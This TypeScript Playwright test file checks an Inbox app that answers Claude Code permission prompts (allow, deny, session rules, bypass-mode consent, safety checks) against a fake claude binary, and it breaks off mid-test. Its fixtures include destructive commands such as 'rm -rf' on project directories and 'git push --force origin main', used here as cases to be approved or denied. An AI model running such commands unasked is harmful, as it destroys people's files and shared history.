/**
 * Launch, PR 2 (.ops/work/launch-plan/PLAN.md "Permission hook"): Claude
 * Code's permission prompts answered in the launch thread, proved in a real
 * browser against the compiled binary. Nothing in the Inbox is mocked. The
 * fake `claude` (tests/helpers/fake-claude/) plays each prompt as Claude Code
 * does: it lists itself waiting on a "permission prompt" and runs the launch
 * settings file's real PermissionRequest command, `<this binary> inbox
 * permission-hook`, with Claude Code's stdin JSON; it reads the hook's stdout
 * to allow or deny. The real Claude Code, the real home and the person's Inbox
 * are never touched: temp HOME and PLANNOTATOR_DATA_DIR,
 * PLANNOTATOR_INBOX_CONNECT=0, PLANNOTATOR_UPDATE_CHECK=0, NO_BROWSER.
 *
 *  1. Allow once: the card in the launch thread (the action, the command, its
 *     purpose and folder, Allow once / Allow `bun run` for this session / Deny),
 *     its header the run line, the foot "1 permission waiting", the row in
 *     Stopped on you; the hook prints a bare allow (no updatedInput);
 *     the agent goes on; the answer never reaches the session's own poll;
 *     the record states the click ("You approved"); at rest (no
 *     line) the ⋯ menu still has Copy attach command.
 *  2. Allow for this session: updatedPermissions, destination session.
 *  3. Deny with a reason: deny, the reason in the message, and the agent goes on.
 *  4. Answered in Terminal: the hook is ended; the card shrinks to its record
 *     ("Answered in Terminal") and can no longer be answered.
 *  5. Stop while waiting: withdrawn at once ("No longer waiting.").
 *  6. The Inbox stops mid-wait and starts again: the hook keeps waiting, and the
 *     answer given after the restart decides; one question, never two.
 *  7. ExitPlanMode: the hook prints nothing at once, and no question appears.
 *  8. Only the window answers: a local call with no page Origin is refused
 *     (403 window_only) and decides nothing; the window still answers.
 *  9. Launch turned off while a question waits: the question is withdrawn,
 *     and nothing draws as a permission card.
 * 10. The approved card (approval "inbox-permission-prompt"): Bash by its
 *     session rule, Write by Allow once (focused, Enter), WebFetch denied with
 *     a reason, Edit allowed with a switch to Auto mode (setMode auto); no Full
 *     permissions (this person never accepted Claude Code's bypass notice);
 *     four one-line records after.
 * 11. Full permissions, with the person's bypass consent: the launch record
 *     decides the start (Try again after the switch went off still starts in
 *     bypass mode); a full launch asks nothing but a safety check, and that
 *     comes to the card (the plugin's own PermissionRequest hook turns Claude's
 *     skip export off, so only the Inbox hook can carry it), "waiting on a
 *     safety check": Approve (once, on a phone too), Deny, and on the agent's
 *     own computer Answer in Terminal. A Deny counts, and the line never says
 *     "waiting on a permission prompt" after it. Answer in Terminal: the hook
 *     prints nothing, Terminal opens attached, and the run line says the
 *     session waits on its dialog; approved there, the call goes on.
 *     In an auto-mode launch (pinned to default mode) a confirm the first time,
 *     then setMode bypassPermissions (the session switches); its next safety
 *     check, the hook input now saying bypass mode, gets the same card, and
 *     with no one in Terminal Claude's dialog blocks the call by itself.
 * 11a. An ask rule of the person's own (`permissions.ask`), not bypass mode:
 *     Approve on the card counts. Answer in Terminal hands the next one over:
 *     the hook prints nothing, Terminal opens, and the dialog takes it.
 * 11b. Without that consent: Full permissions is never offered, the switch on
 *     starts in auto mode with no allow flag, and Settings says why (the notice
 *     to accept, or bypass turned off in Claude Code's settings).
 * 12. A second Enter right after an answer never allows the prompt that just
 *     arrived: the card ignores activation until it has been on screen.
 * 13. A five-rule session choice shows every rule (desktop and phone, nothing
 *     clipped); a crafted link (a host that normalizes, a secret in the query,
 *     user info) is shown exactly as sent, with its real host.
 * 14. The switch never set, and the login shell runs Claude in bypass mode: with
 *     consent the launch starts in bypass mode and asks nothing, no card; Settings →
 *     Agents shows the switch on, following the shell (and why it does not
 *     apply without consent).
 * 15. Auto mode refused (a CLI without it), for a person whose own default mode
 *     is bypass: started again with no permission mode and the launch's settings
 *     pinned to default mode, so its prompts still come to the card.
 * 16. A person whose Claude settings set a default mode: no permission mode on
 *     argv (never forced to auto), before the shell's export; prompts come to
 *     the card.
 *
 * Pictures: LAUNCH_PR2_SHOTS_DIR (default .local/proof/launch-pr2). Build the
 * binary first (see inbox.spec.ts), then
 * `bunx playwright test -c tests/e2e/playwright.config.ts inbox-launch-permission.spec.ts`.
 */
import { expect, test, type Browser, type BrowserContext, type Locator, type Page } from './inbox-test';
import { spawnSync } from 'node:child_process';
import { existsSync, mkdirSync, readdirSync, readFileSync, realpathSync, rmSync, writeFileSync } from 'node:fs';
import { join, resolve } from 'node:path';
import { NO_BROWSER } from '../helpers/no-browser';
import { markTourDecided } from '../helpers/tour-decided';
import { installFakeClaude, type FakeClaude, type FakePermissionPrompt } from '../helpers/fake-claude';
import { inboxScratch, rememberInboxOf, removeInboxScratch, stopScratchInbox } from './inbox-scratch';
import { nextPostAnswer } from './page-answer';

const repo = resolve(__dirname, '../..');
const binary = resolve(process.env.PLANNOTATOR_E2E_BINARY ?? join(repo, '.local/plannotator'));
const shots = resolve(process.env.LAUNCH_PR2_SHOTS_DIR ?? join(repo, '.local/proof/launch-pr2'));
const WIDE = { width: 1440, height: 900 };
const PHONE = { width: 390, height: 844 };

const BUILD: FakePermissionPrompt = {
  tool_name: 'Bash',
  tool_input: { command: 'bun run --cwd apps/inbox build', description: 'Build the Inbox bundle' },
  permission_suggestions: [{ type: 'addRules', rules: [{ toolName: 'Bash', ruleContent: 'bun run:*' }], behavior: 'allow', destination: 'localSettings' }],
};
const SESSION_CHOICE = 'Allow bun run for this session';
/** A safety check (Claude Code asks even in bypass mode, unless no PermissionRequest hook exists at all, the plugin's included, and its export waives it). */
const RM_DIST: FakePermissionPrompt = { tool_name: 'Bash', tool_input: { command: 'rm -rf apps/inbox/dist' }, safetyCheck: true };
/** The person's own `permissions.ask` rule (Claude: "Permission rule Bash(touch:*) requires confirmation"): person-only in any mode. */
const ASK_TOUCH: FakePermissionPrompt = { tool_name: 'Bash', tool_input: { command: 'touch allowed.txt' }, askRule: true };
const ASK_TOUCH_2: FakePermissionPrompt = { tool_name: 'Bash', tool_input: { command: 'touch second.txt' }, askRule: true };
const RM_CACHE: FakePermissionPrompt = { tool_name: 'Bash', tool_input: { command: 'rm -rf packages/inbox/cache' }, safetyCheck: true };
const RM_BUILD_DIR: FakePermissionPrompt = { tool_name: 'Bash', tool_input: { command: 'rm -rf packages/inbox/build' }, safetyCheck: true };
/** The person accepted Claude Code's bypass notice once (their own user settings). */
const CONSENT = { skipDangerousModePermissionPrompt: true };
const NEEDS_CONSENT = "Claude Code: accept its bypass notice once in Terminal to use this. Until then its sessions start without it.";

interface World {
  root: string;
  home: string;
  dataDir: string;
  env: Record<string, string>;
  url: string;
  port: number;
  fake: FakeClaude;
  project: string;
  context: BrowserContext;
  page: Page;
  errors: string[];
}
let world: World;

function git(dir: string): string {
  mkdirSync(dir, { recursive: true });
  spawnSync('/usr/bin/git', ['init', '-q'], { cwd: dir, env: { PATH: '/usr/bin:/bin', HOME: world.home, GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_NOSYSTEM: '1' } });
  return realpathSync(dir);
}

/** The person's own Claude user settings in the temp HOME (the plugin stays on): bypass consent, a default mode. */
function claudeSettings(extra: Record<string, unknown>): void {
  writeFileSync(join(world.home, '.claude', 'settings.json'), JSON.stringify({ enabledPlugins: { 'plannotator@plannotator': true }, ...extra }));
}

function writeConfig(patch: Record<string, unknown>): void {
  const file = join(world.dataDir, 'config.json');
  const config = existsSync(file) ? (JSON.parse(readFileSync(file, 'utf8')) as Record<string, unknown>) : {};
  writeFileSync(file, JSON.stringify({ ...config, ...patch }));
}

function startInbox(): void {
  const started = spawnSync(binary, ['inbox', '--background'], { env: world.env, encoding: 'utf8', timeout: 60_000 });
  expect(started.status, started.stderr).toBe(0);
  rememberInboxOf(world.dataDir);
  const registry = JSON.parse(readFileSync(join(world.dataDir, 'inbox', 'inbox.json'), 'utf8')) as { port: number };
  world.url = started.stdout.trim();
  world.port = registry.port;
}

async function agentWrites(project: string, session: string, body: string): Promise<void> {
  const response = await fetch(`http://127.0.0.1:${world.port}/mcp`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', Accept: 'application/json, text/event-stream' },
    body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name: 'send_message', arguments: { body, project_path: project, agent_session: session, agent_host: 'claude-code' } } }),
  });
  expect(response.status).toBe(200);
}

async function shot(page: Page, name: string, options: { scheme?: 'light' | 'dark' } = {}): Promise<void> {
  mkdirSync(shots, { recursive: true });
  await page.emulateMedia({ colorScheme: options.scheme ?? 'light', reducedMotion: 'reduce' });
  await page.waitForFunction((dark) => document.documentElement.classList.contains('light') !== dark, options.scheme === 'dark', { timeout: 3000 }).catch(() => undefined);
  await page.waitForTimeout(300);
  await page.screenshot({ path: join(shots, `${name}.png`) });
  await page.emulateMedia({ colorScheme: 'light', reducedMotion: 'no-preference' });
}

const dialog = (page: Page) => page.locator('dialog[data-compose]');
const pane = (page: Page) => page.locator('section.ib-pane');
/** The waiting permission card (an answered one is a one-line record, `[data-perm-record]`). */
const card = (page: Page) => pane(page).locator('section.pc-card[data-permission]').last();
const record = (page: Page, outcome: string) => pane(page).locator(`[data-perm-record="${outcome}"]`);
/** The waiting card's answers are armed (they ignore activation for a moment after it appears or takes focus). */
const armed = (page: Page) => expect(card(page)).toHaveAttribute('data-perm-armed', '', { timeout: 30_000 });
/** From now on, note every state the thread's run line takes, however briefly: `runLinesSeen` reads them in order. */
const watchRunLine = (page: Page) =>
  page.evaluate(() => {
    const seen: string[] = [];
    (window as unknown as { __runLines: string[] }).__runLines = seen;
    const note = () => {
      for (const el of document.querySelectorAll('section.ib-pane [data-run]')) {
        const state = el.getAttribute('data-run')!;
        if (seen.at(-1) !== state) seen.push(state);
      }
    };
    new MutationObserver(note).observe(document.body, { subtree: true, childList: true, attributes: true, attributeFilter: ['data-run'] });
    note();
  });
const runLinesSeen = (page: Page) => page.evaluate(() => (window as unknown as { __runLines: string[] }).__runLines);
/** Whether an element's text sits on one line (every line box at the same top). */
const oneLine = (target: Locator) =>
  target.evaluate((el) => {
    const range = document.createRange();
    range.selectNodeContents(el);
    return new Set([...range.getClientRects()].filter((r) => r.width > 0).map((r) => Math.round(r.top))).size === 1;
  });
/** An element's right edge inside the card's, and nothing of it clipped. */
const fitsCard = (page: Page, selector: string) =>
  card(page).evaluate((c, sel) => {
    const el = c.querySelector<HTMLElement>(sel)!;
    const box = c.getBoundingClientRect();
    const r = el.getBoundingClientRect();
    return { inside: r.right <= box.right + 0.5 && r.left >= box.left - 0.5, unclipped: el.scrollWidth <= el.clientWidth + 1 };
  }, selector);

async function waitFor<T>(what: string, check: () => T | null | undefined | false, timeoutMs = 30_000): Promise<T> {
  const deadline = Date.now() + timeoutMs;
  for (;;) {
    const value = check();
    if (value) return value;
    if (Date.now() > deadline) throw new Error(`timed out waiting for ${what}`);
    await new Promise((r) => setTimeout(r, 100));
  }
}

/** New message → To → "Claude Code New session" → words → Send; then open the thread. */
async function launch(page: Page, words: string): Promise<{ threadId: string; launchId: string }> {
  await page.goto(world.url);
  await page.locator('[data-window-strip] [data-open-compose]').click();
  const d = dialog(page);
  await expect(d).toBeVisible();
  await d.locator('[data-compose-to]').click();
  await d.locator('[data-compose-start="claude-code"]').click();
  await d.getByRole('textbox', { name: 'Message' }).fill(words);
  const answer = await nextPostAnswer<{ thread_id: string; launch: { id: string } }>(page, '/api/inbox/messages');
  await d.locator('[data-compose-send]').click();
  const body = await answer();
  await expect(d).toHaveCount(0);
  await page.goto(`${world.url}#thread=${body.thread_id}`);
  await page.reload();
  await expect(pane(page).locator('[data-launched]')).toBeAttached();
  return { threadId: body.thread_id, launchId: body.launch.id };
}

type ThreadRead = { serverSession: string; thread: { messages: { id: string; author: { kind: string; session?: string | null }; body: string; reply_to?: string | null; to?: { session: string } | null; delivery?: { session: string } | null }[] }; run?: { state: string } | null };
const readThread = (page: Page, threadId: string) => page.evaluate(async (id) => (await fetch(`/api/inbox/threads/${id}`)).json(), threadId) as Promise<ThreadRead>;
/** The launched thread's Claude session (its root's `to`, once started): what `localAnswer` names. */
const sessionOf = async (page: Page, threadId: string) => {
  const session = (await readThread(page, threadId)).thread.messages[0]?.to?.session;
  expect(session).toMatch(/^[0-9a-f-]{36}$/);
  return session!;
};

/** The person's answer on the card: one click (or Deny with a reason: the field, then "Deny and send"). */
async function answer(page: Page, pick: { choice?: 'Allow once' | 'session' | 'Deny' | 'Auto mode'; reason?: string }): Promise<void> {
  const c = card(page);
  // The answers ignore activation for ARM_MS after the card appears or takes focus.
  await armed(page);
  if (pick.reason) {
    await c.locator('[data-perm="reason"]').click();
    await c.getByRole('textbox', { name: 'Why you deny this, for Claude' }).fill(pick.reason);
    await c.locator('[data-perm-deny-send]').click();
    return;
  }
  const target = { 'Allow once': '[data-perm="once"]', session: '[data-perm="session"]', Deny: '[data-perm="deny"]', 'Auto mode': '[data-perm-mode="auto"]' }[pick.choice!];
  await c.locator(target).click();
}

test.describe.configure({ mode: 'serial' });

test.beforeAll(async ({ browser }: { browser: Browser }) => {
  expect(existsSync(binary), `build the binary first: ${binary}`).toBe(true);
  if (existsSync(shots)) for (const name of readdirSync(shots)) if (name.endsWith('.png')) rmSync(join(shots, name));
  const root = inboxScratch('plannotator-inbox-launch-perm-e2e-');
  const home = join(root, 'home');
  const bin = join(root, 'bin');
  const dataDir = join(root, 'data');
  for (const dir of [home, bin, dataDir]) mkdirSync(dir, { recursive: true });
  mkdirSync(join(home, '.claude'), { recursive: true });
  writeFileSync(join(home, '.claude', 'settings.json'), JSON.stringify({ enabledPlugins: { 'plannotator@plannotator': true } }));
  const fake = installFakeClaude({ bin, state: join(root, 'fake-claude') });
  world = { root, home, dataDir, env: {}, url: '', port: 0, fake, project: '', context: undefined as never, page: undefined as never, errors: [] };
  markTourDecided(dataDir);
  writeConfig({ inboxLaunch: { enabled: true } });
  world.env = {
    PATH: `${bin}:/usr/bin:/bin`,
    HOME: home,
    SHELL: fake.shell,
    PLANNOTATOR_DATA_DIR: dataDir,
    PLANNOTATOR_BROWSER: NO_BROWSER,
    NO_BROWSER,
    PLANNOTATOR_INBOX_CONNECT: '0',
    PLANNOTATOR_INBOX_TAILSCALE: '0',
    PLANNOTATOR_INBOX_PHONES: '0',
    PLANNOTATOR_INBOX_NOTES: '0',
    PLANNOTATOR_UPDATE_CHECK: '0',
    PLANNOTATOR_RELAY_URL: 'http://127.0.0.1:9',
  };
  startInbox();
  await fetch(`http://127.0.0.1:${world.port}/api/inbox/settings`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ notifications: { dismissed: true } }) });
  world.project = git(join(home, 'plannotator', 'plannotator'));
  await agentWrites(git(join(home, 'workspaces-cli')), 'ses-ws', 'Token refresh fails after the laptop sleeps. I traced it to the clock skew check.');
  await agentWrites(world.project, 'ses-pl', 'Reach agents on a remote machine over SSH: a sketch of the relay.');
  const context = await browser.newContext({ viewport: WIDE, deviceScaleFactor: 2, colorScheme: 'light' });
  const page = await context.newPage();
  page.on('pageerror', (error) => world.errors.push(error.message));
  world.context = context;
  world.page = page;
});

test.afterAll(async () => {
  try {
    world?.fake.stopAll();
    await world?.context?.close();
  } finally {
    await removeInboxScratch();
  }
});

test.afterEach(() => {
  // Each test starts from a quiet fake: no prompt, no local answer.
  world.fake.configure({ prompts: [], localAnswer: null, hold: false, workMs: 800, body: '', fault: null, refuseAuto: false });
  // No bypass consent, no default mode of their own.
  claudeSettings({});
});

test('allow once: the question in the launch thread, the waiting line and the foot; allow with the tool input only; the agent goes on; never a second turn', async ({ browser }) => {
  const { page, fake } = world;
  fake.configure({ prompts: [BUILD] });
  const { threadId, launchId } = await launch(page, 'The Settings search should match fuzzy, not prefix. Rebuild the Inbox bundle to check the chunk size.');
  const p = pane(page);


  // The card: its own frame, the runtime and its status in the header, the action, the exact request, the answers.
  await expect(card(page)).toBeVisible({ timeout: 30_000 });
  const c = card(page);
  await expect(c.locator('.pc-agent-words')).toContainText('Build the Inbox bundle');
  await expect(c.locator('.pc-title')).toHaveText('bun run --cwd apps/inbox build');
  await expect(c.locator('[data-perm-detail]')).toHaveCount(0);
  await c.locator('[data-perm-command]').click();
  await expect(c.locator('[data-perm-detail]')).toHaveText('bun run --cwd apps/inbox build');
  await expect(c.locator('.pc-script .pc-path')).toHaveText('~/plannotator/plannotator');
  await c.locator('[data-perm-command]').click();
  await expect(c.locator('[data-perm-detail]')).toHaveCount(0);
  await expect(c.locator('.pc-row button')).toHaveText(['Approve', SESSION_CHOICE, 'Deny', 'Deny with a reason']);
  // One quiet line keeps this command in the person's rules for this repo; nothing else on the card changed.
  await expect(c.locator('[data-perm="always"]')).toHaveText(/^Always allow bun run --cwd apps\/inbox build in \S+$/);
  await expect(c.locator('.pc-modes', { hasText: 'Or allow this and switch the session to' })).toHaveCount(1);
  // The header is the run line while the session waits (no second line under the card), and the foot and the row.
  // Under a minute: no "· 1 min" yet.
  await expect(c.locator('[data-run="waiting_answer"]')).toContainText(/Claude Code is waiting for your permission(?! · \d)/, { timeout: 15_000 });
  await expect(p.locator('[data-run]')).toHaveCount(1);
  await expect(p.locator('[data-run="waiting_answer"] [data-run-stop]')).toBeVisible();
  await expect(p.locator('[data-open-questions]')).toContainText('1 permission waiting');
  // The row: the list holds still while a thread is open (the launched row was drawn in folded Quiet),
  // so it is read again as it now is: Stopped on you, unread.
  await page.reload();
  await expect(card(page)).toBeVisible();
  await expect(page.locator(`button[data-thread-id="${threadId}"]`)).toHaveAttribute('data-section', 'stopped');
  // The question is the Claude Code permission identity, never the session itself, and does not wake it.
  const read = await readThread(page, threadId);
  const question = read.thread.messages.find((m) => m.author.session?.startsWith('perm:'))!;
  expect(question).toBeTruthy();
  expect(read.run?.state).toBe('waiting_answer');
  await shot(page, 'permission-waiting');
  await shot(page, 'permission-waiting-dark', { scheme: 'dark' });

  // The phone: the same card, its header the line.
  const phone = await browser.newContext({ viewport: PHONE, deviceScaleFactor: 3, isMobile: true, hasTouch: true, colorScheme: 'light' });
  try {
    const mobile = await phone.newPage();
    await mobile.goto(`${world.url}#thread=${threadId}`);
    await expect(card(mobile)).toBeVisible();
    await expect(card(mobile).locator('[data-run="waiting_answer"]')).toBeVisible();
    await card(mobile).scrollIntoViewIfNeeded();
    await shot(mobile, 'permission-waiting-phone');
    await shot(mobile, 'permission-waiting-phone-dark', { scheme: 'dark' });
  } finally {
    await phone.close();
  }

  // Allow once.
  await answer(page, { choice: 'Allow once' });
  const [result] = await waitFor('the prompt decided', () => (fake.permissions().length > 0 ? fake.permissions() : null));
  expect(result!.outcome).toBe('ran');
  expect(result!.exitCode).toBe(0);
  expect(result!.output).toEqual({ hookSpecificOutput: { hookEventName: 'PermissionRequest', decision: { behavior: 'allow' } } });
  // The agent goes on and answers; the line goes once it rests.
  await expect(p.locator('article.ib-message[data-author="agent"]').last()).toContainText('[Bash ran]', { timeout: 30_000 });
  await expect(p.locator('[data-run]')).toHaveCount(0, { timeout: 30_000 });
  // Answered, the card is one framed line in its place; the reply that carried the answer is not shown.
  await expect(card(page)).toHaveCount(0);
  await expect(record(page, 'once')).toContainText('You approved');
  await expect(record(page, 'once')).toContainText('bun run --cwd apps/inbox build');
  await record(page, 'once').locator('.pc-rec-line').click();
  await expect(record(page, 'once').locator('[data-perm-detail]')).toHaveText('bun run --cwd apps/inbox build');
  await expect(p.locator('article.ib-message[data-author="person"]')).toHaveCount(1);
  await shot(page, 'permission-answered');
  // At rest there is no line, and ⋯ still has Copy attach command.
  await p.locator('[data-thread-more]').click();
  await expect(page.locator('[data-thread-menu] [data-launch-item]')).toHaveText(['Copy attach command', 'Stop Claude Code', 'Delete Claude Code session…']);
  await page.keyboard.press('Escape');
  // The answer went to the permission identity (the hook's call recorded it), never to the session's poll.
  const after = await readThread(page, threadId);
  const reply = after.thread.messages.find((m) => m.author.kind === 'person' && m.reply_to === question.id)!;
  expect(reply.delivery?.session).toBe(question.author.session);
  expect(fake.delivered()).not.toContain(reply.id);
  expect(fake.delivered()).toEqual([threadId]);
  expect(launchId).toMatch(/^lch_/);
  expect(world.errors).toEqual([]);
});

/** Every different foot the page draws while a card waits, frame by frame: its words, its height and where Reply is. */
const watchFoot = (page: Page) => page.evaluate(() => {
  const seen: string[] = [];
  (window as unknown as { feet: string[] }).feet = seen;
  const frame = () => {
    const foot = document.querySelector<HTMLElement>('section.ib-pane .ib-pfoot');
    if (foot && document.querySelector('section.ib-pane [data-permission]')) {
      const reply = foot.querySelector('[data-reply-button]')?.getBoundingClientRect();
      const now = `${foot.innerText.replace(/\s+/g, ' ').trim()} | ${foot.getBoundingClientRect().height} | ${reply ? `${reply.x},${reply.y}` : 'no Reply'}`;
      if (!seen.includes(now)) seen.push(now);
    }
    requestAnimationFrame(frame);
  };
  frame();
});
const feetOf = (page: Page) => page.evaluate(() => (window as unknown as { feet: string[] }).feet);

test('an Approve on its way is no draft: the foot stays as it was in every window, a failed one says so on the card and goes again, and a real draft stays', async ({ browser }) => {
  const { page, fake } = world;
  fake.configure({ prompts: [BUILD, { ...BUILD, tool_input: { command: 'bun run --cwd apps/review build', description: 'Build the review bundle' } }] });
  const { threadId } = await launch(page, 'Build both bundles.');
  await expect(card(page)).toBeVisible({ timeout: 30_000 });
  const phone = await browser.newContext({ viewport: { width: 320, height: 700 }, isMobile: true, hasTouch: true });
  try {
    const small = await phone.newPage();
    await small.goto(`${world.url}#thread=${threadId}`);
    await expect(card(small)).toBeVisible();
    // The card's answer is saved at once and leaves late: the first is lost, the next ones take a second.
    let lost = 1;
    await page.route('**/api/inbox/messages/*/reply', async (route) => {
      await new Promise((r) => setTimeout(r, 1_000));
      return lost-- > 0 ? route.abort() : route.continue();
    });
    await armed(page);
    await small.waitForTimeout(500); // the phone's thread has slid in
    for (const one of [page, small]) await watchFoot(one);
    await answer(page, { choice: 'Allow once' });
    await expect(card(page)).toContainText('Your answer was not sent. Try again.');
    await answer(page, { choice: 'Allow once' });
    for (const one of [page, small]) {
      await expect(record(one, 'once')).toHaveCount(1, { timeout: 30_000 });
      expect(await feetOf(one)).toHaveLength(1);
      expect((await feetOf(one))[0]).toMatch(/^Reply/);
    }

    // The person's own words wait beside the next one: they stay, and the answer is not counted with them.
    await expect(card(page)).toBeVisible({ timeout: 30_000 });
    await pane(page).locator('[data-reply-button]').click();
    await pane(page).getByRole('textbox', { name: /^Reply to Claude Code/ }).fill('Then compare their sizes.');
    await page.keyboard.press('Escape');
    const foot = pane(page).locator('.ib-pfoot');
    await expect(foot.getByRole('button', { name: 'Edit draft' })).toBeVisible();
    await page.waitForTimeout(500);
    await watchFoot(page);
    await answer(page, { choice: 'Allow once' });
    await expect(record(page, 'once')).toHaveCount(2, { timeout: 30_000 });
    expect(await feetOf(page)).toHaveLength(1);
    expect((await feetOf(page))[0]).not.toMatch(/pick/);
    await expect(foot.getByRole('button', { name: 'Edit draft' })).toBeVisible();
  } finally {
    await page.unroute('**/api/inbox/messages/*/reply');
    await phone.close();
  }
});

test('allow for this session: allow with the update for this session (never the person\'s settings files)', async () => {
  const { page, fake } = world;
  const before = fake.permissions().length;
  fake.configure({ prompts: [BUILD] });
  await launch(page, 'Run the Inbox build again after the scorer change.');
  await expect(card(page)).toBeVisible({ timeout: 30_000 });
  await answer(page, { choice: 'session' });
  const result = await waitFor('the prompt decided', () => fake.permissions()[before]);
  expect(result.outcome).toBe('ran');
  expect(result.output?.hookSpecificOutput?.decision).toEqual({
    behavior: 'allow',
    updatedPermissions: [{ type: 'addRules', rules: [{ toolName: 'Bash', ruleContent: 'bun run:*' }], behavior: 'allow', destination: 'session' }],
  });
});

test('always allow: one upload to a bucket, kept in the person\'s rules for this repo; the next one to that bucket runs with no card, another bucket asks', async () => {
  const { page, fake } = world;
  const upload = (file: string, bucket = 'acme-install') => ({ tool_name: 'Bash', tool_input: { command: `aws s3 cp ./${file} s3://${bucket}/scripts/${file}` } });
  const before = fake.permissions().length;
  fake.configure({ prompts: [upload('install.sh')] });
  await launch(page, 'Upload the install script.');
  await expect(card(page)).toBeVisible({ timeout: 30_000 });
  await armed(page);
  const always = card(page).locator('[data-perm="always"]');
  await expect(always).toHaveText(/^Always allow aws s3 cp on s3:\/\/acme-install in \S+$/);
  await always.click();
  expect((await waitFor('the prompt decided', () => fake.permissions()[before])).output?.hookSpecificOutput?.decision).toEqual({ behavior: 'allow' });
  await expect(record(page, 'always')).toContainText(/allowed from now on aws s3 cp on s3:\/\/\S+ in \S+/);
  const rules = String((JSON.parse(readFileSync(join(world.dataDir, 'config.json'), 'utf8')) as { prompts?: { inbox?: { rules?: string } } }).prompts?.inbox?.rules ?? '');
  expect(rules).toMatch(/^In \S+, agents may run `aws s3 cp` on `s3:\/\/acme-install` without asking\.$/m);
  // The next upload to that bucket: allowed by the hook with no card in its thread.
  fake.configure({ prompts: [upload('uninstall.sh')] });
  const next = await launch(page, 'Upload the uninstall script.');
  expect((await waitFor('the second prompt decided', () => fake.permissions()[before + 1])).output?.hookSpecificOutput?.decision).toEqual({ behavior: 'allow' });
  const read = await readThread(page, next.threadId);
  expect(read.thread.messages.filter((m) => m.author.session?.startsWith('perm:'))).toHaveLength(0);
  // Another bucket is asked.
  fake.configure({ prompts: [upload('install.sh', 'other-bucket')] });
  await launch(page, 'Upload it to the other bucket too.');
  await expect(card(page)).toBeVisible({ timeout: 30_000 });
  await answer(page, { choice: 'Deny' });
  // Landed before the next test counts the prompts.
  expect((await waitFor('the other bucket denied', () => fake.permissions()[before + 2])).outcome).toBe('denied');
});

test('deny with a reason: deny, the reason carried, and the agent goes on without the tool', async () => {
  const { page, fake } = world;
  const before = fake.permissions().length;
  fake.configure({ prompts: [{ tool_name: 'Bash', tool_input: { command: 'git push --force origin main' } }] });
  await launch(page, 'Ship the scorer change.');
  await expect(card(page)).toBeVisible({ timeout: 30_000 });
  // No suggestion from Claude Code: no session choice.
  await expect(card(page).locator('.pc-row button')).toHaveText(['Approve', 'Deny', 'Deny with a reason']);
  await answer(page, { reason: 'Never force-push main. Open a pull request instead.' });
  const result = await waitFor('the prompt decided', () => fake.permissions()[before]);
  expect(result.outcome).toBe('denied');
  const decision = result.output?.hookSpecificOutput?.decision;
  expect(decision?.behavior).toBe('deny');
  expect(decision?.message).toContain('Do not retry it');
  expect(decision?.message).toContain('Their reason: Never force-push main. Open a pull request instead.');
  await expect(pane(page).locator('article.ib-message[data-author="agent"]').last()).toContainText('[Bash denied]', { timeout: 30_000 });
  await record(page, "deny").last().locator(".pc-rec-line").click();
  await expect(record(page, 'deny').last()).toContainText('You said: “Never force-push main. Open a pull request instead.”');
});

test('answered in Terminal: the hook is ended, and the question is withdrawn and can no longer be answered', async () => {
  const { page, fake } = world;
  const hooksBefore = fake.hooks().length;
  fake.configure({ prompts: [BUILD] });
  const { threadId } = await launch(page, 'Rebuild once more.');
  await expect(card(page)).toBeVisible({ timeout: 30_000 });
  await expect(pane(page).locator('[data-run="waiting_answer"]')).toBeVisible({ timeout: 15_000 });
  // The person answers the dialog in `claude attach`: Claude Code ends the hook and goes on.
  fake.configure({ localAnswer: await sessionOf(page, threadId) });
  const ended = await waitFor('the hook ended', () => fake.hooks()[hooksBefore]);
  expect(ended.local).toBe(true);
  expect(ended.stdout).toBe('');
  // The host reads the session as gone on: the question is withdrawn from the same identity.
  // The card shrinks to its record, which says so; nothing on it answers any more.
  await expect(record(page, 'withdrawn')).toContainText('Answered in Terminal', { timeout: 45_000 });
  await expect(card(page)).toHaveCount(0);
  await expect(pane(page).locator('[data-perm]')).toHaveCount(0);
  await expect(pane(page).locator('[data-run="waiting_answer"]')).toHaveCount(0);
  const read = await readThread(page, threadId);
  expect(read.run?.state).not.toBe('waiting_answer');
  await shot(page, 'permission-withdrawn');
  await shot(page, 'permission-withdrawn-dark', { scheme: 'dark' });
});

test('Stop while waiting: the question is withdrawn at once', async () => {
  const { page, fake } = world;
  fake.configure({ prompts: [BUILD] });
  await launch(page, 'Try the build with the new flag.');
  await expect(card(page)).toBeVisible({ timeout: 30_000 });
  const line = pane(page).locator('[data-run="waiting_answer"]');
  await expect(line).toBeVisible({ timeout: 15_000 });
  await line.locator('[data-run-stop]').click();
  await expect(record(page, 'withdrawn')).toContainText('No longer waiting', { timeout: 10_000 });
  await expect(card(page)).toHaveCount(0);
  await expect(pane(page).locator('[data-run="stopped"]')).toBeVisible();
});

test('the Inbox stops mid-wait and starts again: the hook keeps waiting, and the answer after the restart decides', async () => {
  const { fake } = world;
  const before = fake.permissions().length;
  const hooksBefore = fake.hooks().length;
  fake.configure({ prompts: [BUILD] });
  const { threadId } = await launch(world.page, 'Rebuild after the restart.');
  await expect(card(world.page)).toBeVisible({ timeout: 30_000 });
  await world.context.close();
  await stopScratchInbox(world.dataDir);
  // Down for longer than a few of the hook's 2 s retries: it keeps waiting, it never gives up into Claude Code's dialog.
  await new Promise((r) => setTimeout(r, 7_000));
  expect(fake.hooks().length).toBe(hooksBefore);
  startInbox();
  const context = await world.page.context().browser()!.newContext({ viewport: WIDE, deviceScaleFactor: 2, colorScheme: 'light' });
  const page = await context.newPage();
  page.on('pageerror', (error) => world.errors.push(error.message));
  world.context = context;
  world.page = page;
  await page.goto(`${world.url}#thread=${threadId}`);
  await expect(card(page)).toBeVisible({ timeout: 30_000 });
  // Still one question: the hook came back with its question, it did not ask again.
  await page.waitForTimeout(3_000);
  const read = await readThread(page, threadId);
  expect(read.thread.messages.filter((m) => m.author.session?.startsWith('perm:'))).toHaveLength(1);
  await answer(page, { choice: 'Allow once' });
  const result = await waitFor('the prompt decided', () => fake.permissions()[before]);
  expect(result.outcome).toBe('ran');
});

test('ExitPlanMode: the hook prints nothing at once and no question appears; plan review keeps it', async () => {
  const { page, fake } = world;
  const hooksBefore = fake.hooks().length;
  fake.configure({ prompts: [{ tool_name: 'ExitPlanMode', tool_input: { plan: '# Plan\n\n1. Make the scorer fuzzy.' } }] });
